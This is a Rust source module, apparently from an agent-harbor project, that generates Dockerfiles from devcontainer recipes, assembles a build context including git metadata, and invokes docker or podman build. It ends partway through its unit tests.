// Copyright 2026 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! SC11 — Devcontainer (Docker / Podman) build dispatch for
//! `BaseKind::Devcontainer` recipes.
//!
//! The SC10 `RecipeDriver` wired the schema + dispatch shim but
//! deferred the actual `docker build` orchestration. SC11 fills in
//! the gap: a recipe with `[base] kind = "devcontainer"` is built by
//! generating a Dockerfile dynamically (or reusing a sibling
//! `Dockerfile` next to the recipe TOML) and shelling out to
//! `docker build`.
//!
//! # Why Dockerfile generation rather than `docker create`+`exec`+`commit`?
//!
//! The spec leaves the choice up to the implementation. Dockerfile
//! generation has three advantages over the `create/exec/commit`
//! pattern:
//!
//! 1. **Cache reuse.** Docker's layer cache works per-RUN: each stage
//!    becomes its own layer and gets cached/skipped automatically on
//!    re-builds. The `create/exec/commit` path produces a single
//!    monolithic layer (the diff of the final container) which
//!    invalidates every time *any* stage changes.
//!
//! 2. **Reproducibility.** A generated Dockerfile is a static, human-
//!    inspectable artifact — `ah vm inspect <image>` can surface it
//!    verbatim. The `create/exec/commit` path produces no equivalent
//!    record without auxiliary metadata.
//!
//! 3. **Substrate agnosticism.** Podman, BuildKit, and `nerdctl
//!    build` all accept the same Dockerfile dialect, so the same
//!    generation path works across container runtimes.
//!
//! # When the recipe carries a sibling `Dockerfile`
//!
//! If `<recipe_dir>/Dockerfile` exists, we treat it as the canonical
//! body and append the recipe's `[[stage]]` blocks as `COPY` + `RUN`
//! suffix. This is the SC11 default for the layered images at
//! `packaging/devcontainers/{nix-base,agents-base}` — the Dockerfile
//! is the rich, hand-authored body and the recipe's stage is a thin
//! sanity probe that asserts the build worked.
//!
//! SC28 adds flavor-specific sibling Dockerfiles. When `[base].flavor`
//! is present the dispatcher first looks for `Dockerfile.nixos`,
//! `Dockerfile.ubuntu`, or `Dockerfile.legacy-hybrid` as appropriate
//! before falling back to a plain `Dockerfile`.
//!
//! # Failure mode (no Docker daemon)
//!
//! [`build_devcontainer_image`] returns a structured error so the
//! caller can decide whether to surface it as a build failure or
//! degrade gracefully (e.g. the SC11 CLI prints the rendered
//! Dockerfile + records the cache-key + reports "Docker daemon not
//! reachable — image not materialised" without failing the overall
//! `ah vm build` invocation).

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::process::Command;

use crate::schema::{BaseFlavor, BaseKind, Recipe};

/// Per-build options for the devcontainer dispatch path.
#[derive(Clone, Debug, Default)]
pub struct DockerBuildOptions {
    /// Full path under which the dynamically-generated build context
    /// is written. When `None`, a tempdir is allocated.
    pub build_context_dir: Option<PathBuf>,

    /// Override the runtime binary (`"docker"`, `"podman"`,
    /// `"nerdctl"`). Defaults to `"docker"`.
    pub runtime_bin: Option<String>,

    /// When `true`, skip the actual `docker build` invocation and
    /// only render the Dockerfile + build context (useful for unit
    /// tests that don't have a daemon).
    pub render_only: bool,

    /// Pass-through `--build-arg KEY=VALUE` entries. The recipe's
    /// `[stage.env]` block is folded in automatically; this map
    /// supplies operator overrides.
    pub build_args: HashMap<String, String>,

    /// When `true`, pass `--no-cache` to `docker build`.
    pub no_cache: bool,
}

/// What the devcontainer build path produced.
#[derive(Clone, Debug)]
pub struct DockerBuildOutcome {
    /// The image tag the build produced (`<output_image_pattern>:<tag>`).
    pub image_tag: String,
    /// Absolute path to the build context dir (Dockerfile + COPYable scripts).
    pub build_context: PathBuf,
    /// The rendered Dockerfile body — surfaced for `ah vm inspect`.
    pub dockerfile: String,
    /// `true` when the Dockerfile + context were rendered but
    /// `docker build` was not invoked (no daemon or `render_only`).
    pub build_skipped: bool,
    /// Stderr from `docker build` when the invocation failed.
    /// Empty when `build_skipped == true` or the build succeeded.
    pub build_stderr: String,
}

/// Drive a `BaseKind::Devcontainer` recipe.
///
/// `recipe_root` is the directory the recipe TOML lives in (used to
/// resolve stage `script` paths and the optional sibling
/// `Dockerfile`). `output_image_tag` is the full
/// `<name>:<tag>` to apply to the built image.
pub fn build_devcontainer_image(
    recipe: &Recipe,
    recipe_root: &Path,
    output_image_tag: &str,
    opts: &DockerBuildOptions,
) -> Result<DockerBuildOutcome, DockerBuildError> {
    recipe.validate().map_err(|err| DockerBuildError::InvalidRecipe {
        message: err.to_string(),
    })?;

    if recipe.base.kind != BaseKind::Devcontainer {
        return Err(DockerBuildError::WrongBaseKind);
    }

    let runtime_bin = opts.runtime_bin.as_deref().unwrap_or("docker").to_string();

    // 1. Pick / create the build context dir.
    let owned_tempdir;
    let context_dir: PathBuf = match &opts.build_context_dir {
        Some(p) => {
            std::fs::create_dir_all(p).map_err(|e| DockerBuildError::Io {
                message: format!("create build context {p:?}: {e}"),
            })?;
            p.clone()
        }
        None => {
            owned_tempdir = tempfile::tempdir().map_err(|e| DockerBuildError::Io {
                message: format!("tempdir: {e}"),
            })?;
            let path = owned_tempdir.path().to_path_buf();
            // Leak so the temp dir survives for the lifetime of the
            // build; the caller-owned tempdir would otherwise be
            // dropped at the end of this function and Docker would
            // never see the context. We hand the path back in the
            // outcome so callers that care can clean it up.
            std::mem::forget(owned_tempdir);
            path
        }
    };
    reset_build_context_dir(&context_dir, recipe_root)?;

    // 2. Render the Dockerfile.
    let dockerfile_body =
        if let Some(sibling_dockerfile) = sibling_dockerfile_for_recipe(recipe, recipe_root) {
            // The recipe ships a hand-authored Dockerfile. Use it
            // verbatim as the canonical body; the recipe's stages
            // contribute a sanity-probe suffix.
            let body =
                std::fs::read_to_string(&sibling_dockerfile).map_err(|e| DockerBuildError::Io {
                    message: format!("read {sibling_dockerfile:?}: {e}"),
                })?;
            render_dockerfile_with_sibling(&body, recipe)
        } else {
            // No sibling Dockerfile — generate one from scratch using
            // `base.image` + each stage as `COPY` + `RUN`.
            render_dockerfile_from_scratch(recipe)
        };

    // 3. Materialize the build context: Dockerfile + all stage
    // scripts + any sibling `scripts/` directory + any other
    // files the sibling Dockerfile expects to `COPY`.
    let dockerfile_path = context_dir.join("Dockerfile");
    std::fs::write(&dockerfile_path, dockerfile_body.as_bytes()).map_err(|e| {
        DockerBuildError::Io {
            message: format!("write {dockerfile_path:?}: {e}"),
        }
    })?;

    // Mirror every entry under the recipe root into the build
    // context so any `COPY <path>` directive in the (sibling or
    // generated) Dockerfile resolves. We skip the recipe TOML
    // itself (avoids leaking the recipe into every image layer),
    // dotdirs, the sibling Dockerfile (synthesized into the
    // context separately), and a curated set of noisy build-output
    // / dependency-cache directories that have no business in the
    // image layer (they would bloat the build context by tens of
    // GBs for any project recipe whose `recipe_root` is the
    // project root, the common Layer-3 case). The top-level `.git`
    // metadata is the exception: project devcontainers must support
    // branch creation, diff review, and submodule inspection from
    // inside the image. AH filesystem branches often expose `.git` as
    // a symlink or gitdir pointer outside the recipe root, so we
    // dereference it into a real `.git` directory in the context.
    //
    // The skip list is intentionally narrow: it covers the
    // ubiquitous build/dependency caches across the language
    // ecosystems agent-harbor cares about. Projects that need
    // bespoke ignore patterns should ship a `.dockerignore` in
    // their recipe root (Docker honours it transparently); the
    // skips here are belt-and-suspenders for the common case.
    const SKIP_TOP_LEVEL: &[&str] = &[
        // Recipe metadata + sibling Dockerfile (handled
        // separately above).
        "vm-recipe.toml",
        "devcontainer-recipe.toml",
        "Dockerfile",
        "result",
        // Language toolchain build outputs.
        "target",
        "node_modules",
        "build",
        ".build",
        "dist",
        ".dist",
        "out",
        "_build",
        // Per-tool caches we never want in an image layer.
        ".cargo",
        ".gradle",
        ".m2",
        ".yarn",
        ".pnpm-store",
        // Editor / OS / VCS-state noise.
        ".vscode",
        ".idea",
    ];
    for entry in std::fs::read_dir(recipe_root).map_err(|e| DockerBuildError::Io {
        message: format!("read recipe root: {e}"),
    })? {
        let entry = entry.map_err(|e| DockerBuildError::Io {
            message: format!("read recipe root entry: {e}"),
        })?;
        let name = entry.file_name();
        let name_str = name.to_string_lossy();
        if name_str == ".git" {
            copy_git_metadata(&entry.path(), &context_dir.join(".git")).map_err(|e| {
                DockerBuildError::Io {
                    message: format!("copy git metadata {:?}: {e}", entry.path()),
                }
            })?;
            continue;
        }
        // Skip dotdirs (`.direnv`, `.ah`, `.envrc`, etc.) and the
        // explicit skip list above. Dot-files OTHER than dotdirs
        // (e.g. `.editorconfig`) are still copied because a project's
        // Dockerfile may legitimately reference them.
        if name_str.starts_with('.') && entry.file_type().map(|t| t.is_dir()).unwrap_or(false) {
            continue;
        }
        if name_str == "result" || name_str.starts_with("result-") {
            continue;
        }
        if SKIP_TOP_LEVEL.iter().any(|s| *s == name_str.as_ref()) {
            continue;
        }
        let src = entry.path();
        let dest = context_dir.join(&name);
        if dest.exists() {
            continue;
        }
        let ty = entry.file_type().map_err(|e| DockerBuildError::Io {
            message: format!("stat {src:?}: {e}"),
        })?;
        if ty.is_dir() {
            copy_dir_recursive(&src, &dest).map_err(|e| DockerBuildError::Io {
                message: format!("copy {src:?}: {e}"),
            })?;
        } else if ty.is_file() {
            std::fs::copy(&src, &dest).map_err(|e| DockerBuildError::Io {
                message: format!("copy {src:?}: {e}"),
            })?;
        }
    }
    normalize_submodule_gitdirs(&context_dir).map_err(|e| DockerBuildError::Io {
        message: format!("normalize submodule gitdir files: {e}"),
    })?;

    // Copy each stage's `script` into the build context so the
    // generated `COPY` lines resolve. The dest path mirrors the
    // recipe-relative path so debugging is straightforward.
    for stage in &recipe.stages {
        let src = recipe_root.join(&stage.script);
        if !src.exists() {
            return Err(DockerBuildError::ScriptMissing {
                stage: stage.name.clone(),
                path: src,
            });
        }
        // If the script is already under `scripts/` it was copied
        // by the recursive copy above; skip the duplicate.
        let rel = match src.strip_prefix(recipe_root) {
            Ok(r) => r.to_path_buf(),
            Err(_) => PathBuf::from(format!("stages/{}.sh", stage.name)),
        };
        let dest = context_dir.join(&rel);
        if dest.exists() {
            continue;
        }
        if let Some(parent) = dest.parent() {
            std::fs::create_dir_all(parent).map_err(|e| DockerBuildError::Io {
                message: format!("mkdir {parent:?}: {e}"),
            })?;
        }
        std::fs::copy(&src, &dest).map_err(|e| DockerBuildError::Io {
            message: format!("copy {src:?} -> {dest:?}: {e}"),
        })?;
    }

    // 4. Optionally run `docker build`.
    if opts.render_only {
        return Ok(DockerBuildOutcome {
            image_tag: output_image_tag.to_string(),
            build_context: context_dir,
            dockerfile: dockerfile_body,
            build_skipped: true,
            build_stderr: String::new(),
        });
    }

    // Probe runtime availability before exec.
    if which::which(&runtime_bin).is_err() {
        return Ok(DockerBuildOutcome {
            image_tag: output_image_tag.to_string(),
            build_context: context_dir,
            dockerfile: dockerfile_body,
            build_skipped: true,
            build_stderr: format!(
                "{runtime_bin} not found on PATH; recipe materialised but image not built"
            ),
        });
    }

    let mut argv: Vec<String> = vec![
        "build".to_string(),
        "-t".to_string(),
        output_image_tag.to_string(),
        "-f".to_string(),
        dockerfile_path.display().to_string(),
    ];
    if opts.no_cache {
        argv.push("--no-cache".to_string());
    }
    let mut build_args = opts.build_args.clone();
    if let Some((key, value)) = base_image_build_arg(recipe) {
        build_args.entry(key.to_string()).or_insert(value);
    }
    for (k, v) in &build_args {
        argv.push("--build-arg".to_string());
        argv.push(format!("{k}={v}"));
    }
    // Build-args from the recipe's [stage.env] blocks.
    for stage in &recipe.stages {
        for (k, v) in &stage.env.0 {
            argv.push("--build-arg".to_string());
            argv.push(format!("{k}={v}"));
        }
    }
    argv.push(context_dir.display().to_string());

    let output = Command::new(&runtime_bin).args(&argv).output().map_err(|e| {
        DockerBuildError::SpawnFailed {
            runtime: runtime_bin.clone(),
            reason: e.to_string(),
        }
    })?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr).to_string();
        // Treat "daemon not reachable" as a non-fatal degradation,
        // matching the failure mode in
        // `specs/Public/Nix-Devcontainer/Devcontainer-Design.md`:
        // image not materialised, recipe + context still on disk for
        // operators to consume manually. Other failures (Dockerfile
        // errors, base image pull failures, etc.) surface as
        // BuildFailed so the caller sees them.
        let daemon_unreachable = stderr.contains("Cannot connect to the Docker daemon")
            || stderr.contains("Is the docker daemon running")
            || stderr.contains("connection refused")
            || stderr.contains("error during connect");
        if daemon_unreachable {
            return Ok(DockerBuildOutcome {
                image_tag: output_image_tag.to_string(),
                build_context: context_dir,
                dockerfile: dockerfile_body,
                build_skipped: true,
                build_stderr: stderr,
            });
        }
        return Err(DockerBuildError::BuildFailed {
            image_tag: output_image_tag.to_string(),
            exit_code: output.status.code().unwrap_or(-1),
            stderr,
        });
    }

    Ok(DockerBuildOutcome {
        image_tag: output_image_tag.to_string(),
        build_context: context_dir,
        dockerfile: dockerfile_body,
        build_skipped: false,
        build_stderr: String::new(),
    })
}

fn reset_build_context_dir(context_dir: &Path, recipe_root: &Path) -> Result<(), DockerBuildError> {
    if context_dir == Path::new("/") {
        return Err(DockerBuildError::Io {
            message: "refusing to use filesystem root as Docker build context".to_string(),
        });
    }
    if context_dir.exists() {
        let context_canon = context_dir.canonicalize().map_err(|e| DockerBuildError::Io {
            message: format!("canonicalize build context {context_dir:?}: {e}"),
        })?;
        let recipe_canon = recipe_root.canonicalize().map_err(|e| DockerBuildError::Io {
            message: format!("canonicalize recipe root {recipe_root:?}: {e}"),
        })?;
        if context_canon == recipe_canon {
            return Err(DockerBuildError::Io {
                message: format!(
                    "refusing to clear Docker build context {context_dir:?} because it is the recipe root"
                ),
            });
        }
        for entry in std::fs::read_dir(context_dir).map_err(|e| DockerBuildError::Io {
            message: format!("read build context {context_dir:?}: {e}"),
        })? {
            let entry = entry.map_err(|e| DockerBuildError::Io {
                message: format!("read build context entry in {context_dir:?}: {e}"),
            })?;
            let path = entry.path();
            let ty = entry.file_type().map_err(|e| DockerBuildError::Io {
                message: format!("stat build context entry {path:?}: {e}"),
            })?;
            if ty.is_dir() {
                std::fs::remove_dir_all(&path).map_err(|e| DockerBuildError::Io {
                    message: format!("remove stale build context directory {path:?}: {e}"),
                })?;
            } else {
                std::fs::remove_file(&path).map_err(|e| DockerBuildError::Io {
                    message: format!("remove stale build context file {path:?}: {e}"),
                })?;
            }
        }
    } else {
        std::fs::create_dir_all(context_dir).map_err(|e| DockerBuildError::Io {
            message: format!("create build context {context_dir:?}: {e}"),
        })?;
    }
    Ok(())
}

/// Generate a Dockerfile that wraps the recipe's `[[stage]]` blocks
/// as `COPY` + `RUN` directives appended to a minimal `FROM <base>`
/// header. Used when the recipe does NOT ship a sibling Dockerfile.
fn render_dockerfile_from_scratch(recipe: &Recipe) -> String {
    let mut s = String::new();
    s.push_str(&format!(
        "# Generated by ah-vm-recipe::docker — DO NOT EDIT\n# recipe: {}\nFROM {}\n",
        recipe.recipe.name, recipe.base.image,
    ));
    s.push_str("WORKDIR /tmp/ah-vm-build\n");
    for stage in &recipe.stages {
        append_stage_shares(&mut s, stage);
        s.push_str(&format!(
            "# stage: {}\nCOPY {} /tmp/ah-vm-build/{}-script.sh\n",
            stage.name, stage.script, stage.name,
        ));
        s.push_str("USER root\n");
        s.push_str(&format!(
            "RUN chmod +x /tmp/ah-vm-build/{name}-script.sh\n",
            name = stage.name,
        ));
        if let Some(user) = &stage.user {
            s.push_str(&format!("USER {user}\n"));
        }
        append_stage_run(&mut s, stage);
    }
    append_final_workdir(&mut s, recipe);
    s
}

/// Append the recipe's `[[stage]]` blocks as a probe-suffix on top
/// of a sibling Dockerfile body.
fn render_dockerfile_with_sibling(body: &str, recipe: &Recipe) -> String {
    let mut s = body.trim_end().to_string();
    s.push('\n');
    s.push_str(&format!(
        "\n# Appended by ah-vm-recipe::docker — recipe: {}\n",
        recipe.recipe.name,
    ));
    for stage in &recipe.stages {
        append_stage_shares(&mut s, stage);
        s.push_str(&format!(
            "# probe-stage: {}\nCOPY {} /tmp/ah-vm-build/{}-script.sh\n",
            stage.name, stage.script, stage.name,
        ));
        s.push_str("USER root\n");
        s.push_str(&format!(
            "RUN chmod +x /tmp/ah-vm-build/{name}-script.sh\n",
            name = stage.name,
        ));
        if let Some(user) = &stage.user {
            s.push_str(&format!("USER {user}\n"));
        }
        append_stage_run(&mut s, stage);
    }
    append_final_workdir(&mut s, recipe);
    s
}

fn append_final_workdir(s: &mut String, recipe: &Recipe) {
    if let Some(tag) = recipe
        .stages
        .iter()
        .flat_map(|stage| stage.shares.iter())
        .map(|share| share.tag.as_str())
        .next()
    {
        s.push_str(&format!("WORKDIR /mnt/{tag}\n"));
    }
}

fn append_stage_run(s: &mut String, stage: &crate::schema::Stage) {
    s.push_str("RUN ");
    let env_prefix = stage_env_shell_prefix(stage);
    if !env_prefix.is_empty() {
        s.push_str(&env_prefix);
        s.push(' ');
    }
    s.push_str(&format!(
        "/tmp/ah-vm-build/{name}-script.sh\n",
        name = stage.name,
    ));
}

fn stage_env_shell_prefix(stage: &crate::schema::Stage) -> String {
    stage
        .env
        .0
        .iter()
        .map(|(key, value)| format!("{key}={}", shell_quote(value)))
        .collect::<Vec<_>>()
        .join(" ")
}

fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', "'\"'\"'"))
}

fn append_stage_shares(s: &mut String, stage: &crate::schema::Stage) {
    if stage.shares.is_empty() {
        return;
    }

    s.push_str("USER root\nRUN mkdir -p /mnt\n");
    for share in &stage.shares {
        let chown = stage
            .user
            .as_deref()
            .filter(|user| *user != "root")
            .map(|user| format!("--chown={user}:{user} "))
            .unwrap_or_default();
        s.push_str(&format!("COPY {chown}{} /mnt/{}\n", share.host, share.tag,));
    }
}

fn sibling_dockerfile_for_recipe(recipe: &Recipe, recipe_root: &Path) -> Option<PathBuf> {
    if let Some(flavor) = recipe.base.flavor {
        let flavored = recipe_root.join(flavor_dockerfile_name(flavor));
        if flavored.is_file() {
            return Some(flavored);
        }
    }

    let plain = recipe_root.join("Dockerfile");
    if plain.is_file() {
        return Some(plain);
    }

    // The SC28 agents-base recipe declares the NixOS chain as the
    // default when no flavor is specified. Keep that compatibility
    // narrow: only use the implicit variant when no explicit flavor
    // was given and no plain Dockerfile exists.
    if recipe.base.flavor.is_none() {
        let default_nixos = recipe_root.join("Dockerfile.nixos");
        if default_nixos.is_file() {
            return Some(default_nixos);
        }
    }

    None
}

fn flavor_dockerfile_name(flavor: BaseFlavor) -> &'static str {
    match flavor {
        BaseFlavor::Nixos => "Dockerfile.nixos",
        BaseFlavor::Ubuntu => "Dockerfile.ubuntu",
        BaseFlavor::Hybrid => "Dockerfile.legacy-hybrid",
    }
}

fn base_image_build_arg(recipe: &Recipe) -> Option<(&'static str, String)> {
    let key = match recipe.base.flavor? {
        BaseFlavor::Nixos => "NIXOS_BASE_IMAGE",
        BaseFlavor::Ubuntu => "UBUNTU_BASE_IMAGE",
        BaseFlavor::Hybrid => "NIX_BASE_IMAGE",
    };
    Some((key, recipe.base.image.clone()))
}

fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        let ty = entry.file_type()?;
        let from = entry.path();
        let to = dst.join(entry.file_name());
        if ty.is_dir() {
            copy_dir_recursive(&from, &to)?;
        } else if ty.is_symlink() {
            let target = std::fs::read_link(&from)?;
            #[cfg(unix)]
            std::os::unix::fs::symlink(target, &to)?;
            #[cfg(not(unix))]
            std::fs::copy(&from, &to).map(|_| ())?;
        } else {
            std::fs::copy(&from, &to)?;
            // Preserve executable bit on Unix.
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let perm = entry.metadata()?.permissions();
                let mode = perm.mode();
                let mut new_perm = std::fs::metadata(&to)?.permissions();
                new_perm.set_mode(mode);
                std::fs::set_permissions(&to, new_perm)?;
            }
        }
    }
    Ok(())
}

fn copy_git_metadata(src: &Path, dst: &Path) -> std::io::Result<()> {
    let meta = std::fs::symlink_metadata(src)?;
    if meta.file_type().is_symlink() {
        return copy_git_metadata_target(&src.canonicalize()?, dst);
    }
    if meta.is_dir() {
        return copy_git_metadata_target(src, dst);
    }
    if meta.is_file() {
        let content = std::fs::read_to_string(src)?;
        if let Some(gitdir) = content.strip_prefix("gitdir:") {
            let base = src.parent().unwrap_or_else(|| Path::new("."));
            return copy_git_metadata_target(&base.join(gitdir.trim()).canonicalize()?, dst);
        }
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(src, dst)?;
        return Ok(());
    }
    Err(std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        format!("unsupported .git metadata type at {}", src.display()),
    ))
}

fn normalize_submodule_gitdirs(context_dir: &Path) -> std::io::Result<()> {
    let gitmodules = context_dir.join(".gitmodules");
    if !gitmodules.is_file() {
        return Ok(());
    }
    let content = std::fs::read_to_string(&gitmodules)?;
    for submodule_path in parse_gitmodules_paths(&content) {
        let worktree_git = context_dir.join(&submodule_path).join(".git");
        let module_git = context_dir.join(".git").join("modules").join(&submodule_path);
        if !worktree_git.is_file() || !module_git.is_dir() {
            continue;
        }
        let relative_gitdir = relative_gitdir_from_submodule(&submodule_path);
        std::fs::write(
            worktree_git,
            format!("gitdir: {}\n", relative_gitdir.display()),
        )?;
        rewrite_submodule_worktree_config(&module_git, &submodule_path)?;
    }
    Ok(())
}

fn parse_gitmodules_paths(content: &str) -> Vec<PathBuf> {
    content
        .lines()
        .filter_map(|line| {
            let (key, value) = line.trim().split_once('=')?;
            if key.trim() == "path" {
                Some(PathBuf::from(value.trim()))
            } else {
                None
            }
        })
        .collect()
}

fn relative_gitdir_from_submodule(submodule_path: &Path) -> PathBuf {
    let depth = submodule_path.components().count();
    let mut relative = PathBuf::new();
    for _ in 0..depth {
        relative.push("..");
    }
    relative.push(".git");
    relative.push("modules");
    relative.push(submodule_path);
    relative
}

fn rewrite_submodule_worktree_config(
    module_git: &Path,
    submodule_path: &Path,
) -> std::io::Result<()> {
    let config_path = module_git.join("config");
    if !config_path.is_file() {
        return Ok(());
    }
    let relative_worktree = relative_worktree_from_module(submodule_path);
    let content = std::fs::read_to_string(&config_path)?;
    let mut rewritten = String::with_capacity(content.len());
    for line in content.lines() {
        let trimmed = line.trim_start();
        if trimmed
            .split_once('=')
            .map(|(key, _)| key.trim() == "worktree")
            .unwrap_or(false)
        {
            let indent_len = line.len() - trimmed.len();
            rewritten.push_str(&line[..indent_len]);
            rewritten.push_str("worktree = ");
            rewritten.push_str(&relative_worktree.display().to_string());
            rewritten.push('\n');
        } else {
            rewritten.push_str(line);
            rewritten.push('\n');
        }
    }
    std::fs::write(config_path, rewritten)
}

fn relative_worktree_from_module(submodule_path: &Path) -> PathBuf {
    let depth = submodule_path.components().count() + 2;
    let mut relative = PathBuf::new();
    for _ in 0..depth {
        relative.push("..");
    }
    relative.push(submodule_path);
    relative
}

fn copy_git_metadata_target(src: &Path, dst: &Path) -> std::io::Result<()> {
    if src.is_dir() {
        copy_dir_recursive_deref_symlinks(src, dst)?;
        inline_git_alternates(dst)
    } else if src.is_file() {
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(src, dst)?;
        Ok(())
    } else {
        Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            format!("unsupported gitdir target at {}", src.display()),
        ))
    }
}

fn inline_git_alternates(git_dir: &Path) -> std::io::Result<()> {
    loop {
        let mut alternates = Vec::new();
        collect_git_alternates(git_dir, &mut alternates)?;
        if alternates.is_empty() {
            return Ok(());
        }

        for alternates_file in alternates {
            let objects_dir = alternates_file
                .parent()
                .and_then(Path::parent)
                .ok_or_else(|| {
                    std::io::Error::new(
                        std::io::ErrorKind::InvalidInput,
                        format!("invalid alternates path {}", alternates_file.display()),
                    )
                })?
                .to_path_buf();
            let content = std::fs::read_to_string(&alternates_file)?;
            for line in content.lines() {
                let line = line.trim();
                if line.is_empty() || line.starts_with('#') {
                    continue;
                }
                let alternate = if Path::new(line).is_absolute() {
                    PathBuf::from(line)
                } else {
                    objects_dir.join(line)
                }
                .canonicalize()?;
                if alternate == objects_dir.canonicalize()? {
                    continue;
                }
                copy_dir_contents_deref_symlinks(&alternate, &objects_dir)?;
            }
            std::fs::remove_file(&alternates_file)?;
        }
    }
}

fn collect_git_alternates(dir: &Path, out: &mut Vec<PathBuf>) -> std::io::Result<()> {
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let path = entry.path();
        let meta = std::fs::symlink_metadata(&path)?;
        if meta.is_dir() {
            collect_git_alternates(&path, out)?;
        } else if meta.is_file()
            && path.file_name().and_then(|n| n.to_str()) == Some("alternates")
            && path.parent().and_then(Path::file_name).and_then(|n| n.to_str()) == Some("info")
            && path
                .parent()
                .and_then(Path::parent)
                .and_then(Path::file_name)
                .and_then(|n| n.to_str())
                == Some("objects")
        {
            out.push(path);
        }
    }
    Ok(())
}

fn copy_dir_contents_deref_symlinks(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        copy_entry_deref_symlinks(&entry.path(), &dst.join(entry.file_name()))?;
    }
    Ok(())
}

fn copy_entry_deref_symlinks(src: &Path, dst: &Path) -> std::io::Result<()> {
    let meta = std::fs::symlink_metadata(src)?;
    if meta.file_type().is_symlink() {
        return copy_entry_deref_symlinks(&src.canonicalize()?, dst);
    }
    if meta.is_dir() {
        return copy_dir_recursive_deref_symlinks(src, dst);
    }
    if meta.is_file() {
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(src, dst)?;
        return Ok(());
    }
    Err(std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        format!("unsupported path in git metadata at {}", src.display()),
    ))
}

fn copy_dir_recursive_deref_symlinks(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        copy_entry_deref_symlinks(&entry.path(), &dst.join(entry.file_name()))?;
    }
    Ok(())
}

/// Errors raised by the devcontainer dispatch path.
#[derive(thiserror::Error, Debug)]
pub enum DockerBuildError {
    /// The recipe failed schema validation.
    #[error("invalid recipe: {message}")]
    InvalidRecipe {
        /// Validation error text.
        message: String,
    },

    /// `build_devcontainer_image` was called against a recipe whose
    /// `base.kind` is not [`BaseKind::Devcontainer`].
    #[error("recipe is not a devcontainer recipe (base.kind != \"devcontainer\")")]
    WrongBaseKind,

    /// A stage's `script` file does not exist on disk.
    #[error("stage '{stage}': script not found at {path:?}")]
    ScriptMissing {
        /// Stage name.
        stage: String,
        /// Resolved script path.
        path: PathBuf,
    },

    /// Generic IO error while materialising the build context.
    #[error("io: {message}")]
    Io {
        /// Human-readable context for the underlying IO failure.
        message: String,
    },

    /// `docker build` / `podman build` could not be spawned (binary
    /// missing? exec failed?). The bare "not on PATH" case is
    /// handled non-fatally — this is for actual exec failures.
    #[error("failed to spawn '{runtime}': {reason}")]
    SpawnFailed {
        /// Runtime binary that was attempted.
        runtime: String,
        /// Underlying error message.
        reason: String,
    },

    /// The container runtime returned non-zero from the build.
    #[error("docker build for '{image_tag}' failed (exit {exit_code}): {stderr}")]
    BuildFailed {
        /// Image tag that was being built.
        image_tag: String,
        /// Exit code reported by the runtime.
        exit_code: i32,
        /// Captured stderr.
        stderr: String,
    },
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use crate::schema::Recipe;

    const SIMPLE_DC_RECIPE: &str = r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "install-curl"
script = "stages/install-curl.sh"
user = "root"

[output]
tags = ["latest"]
"#;

    const DC_RECIPE_WITH_SHARE: &str = r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"

[[stage.share]]
host = "."
tag = "workspaces"
mode = "rw"

[stage.env]
AH_PROJECT_ROOT = "/mnt/workspaces"
QUOTED_VALUE = "can't fail"

[output]
tags = ["latest"]
"#;

    fn flavored_dc_recipe(flavor: &str, family: &str, image: &str) -> String {
        format!(
            r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "{image}"
family = "{family}"
flavor = "{flavor}"

[[stage]]
name = "install-curl"
script = "stages/install-curl.sh"
user = "root"

[output]
tags = ["latest"]
"#
        )
    }

    fn write_file(p: &Path, content: &str) {
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(p, content).unwrap();
    }

    #[test]
    fn render_from_scratch_generates_dockerfile_with_one_run_per_stage() {
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let df = render_dockerfile_from_scratch(&recipe);
        assert!(df.contains("FROM debian:12-slim"));
        assert!(df.contains("COPY stages/install-curl.sh"));
        assert!(df.contains("USER root"));
        assert!(df.contains("RUN chmod +x /tmp/ah-vm-build/install-curl-script.sh"));
    }

    #[test]
    fn render_with_sibling_preserves_body_and_appends_stages() {
        let recipe = Recipe::from_str(SIMPLE_DC_RECIPE).unwrap();
        let body = "FROM debian:12\nRUN apt-get update\n";
        let df = render_dockerfile_with_sibling(body, &recipe);
        assert!(df.starts_with("FROM debian:12\nRUN apt-get update"));
        assert!(df.contains("# probe-stage: install-curl"));
        assert!(df.contains("COPY stages/install-curl.sh"));
    }

    #[test]
    fn render_share_copies_project_source_to_mnt_tag() {
        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let df = render_dockerfile_from_scratch(&recipe);
        assert!(df.contains("RUN mkdir -p /mnt"));
        assert!(df.contains("COPY --chown=agent:agent . /mnt/workspaces"));
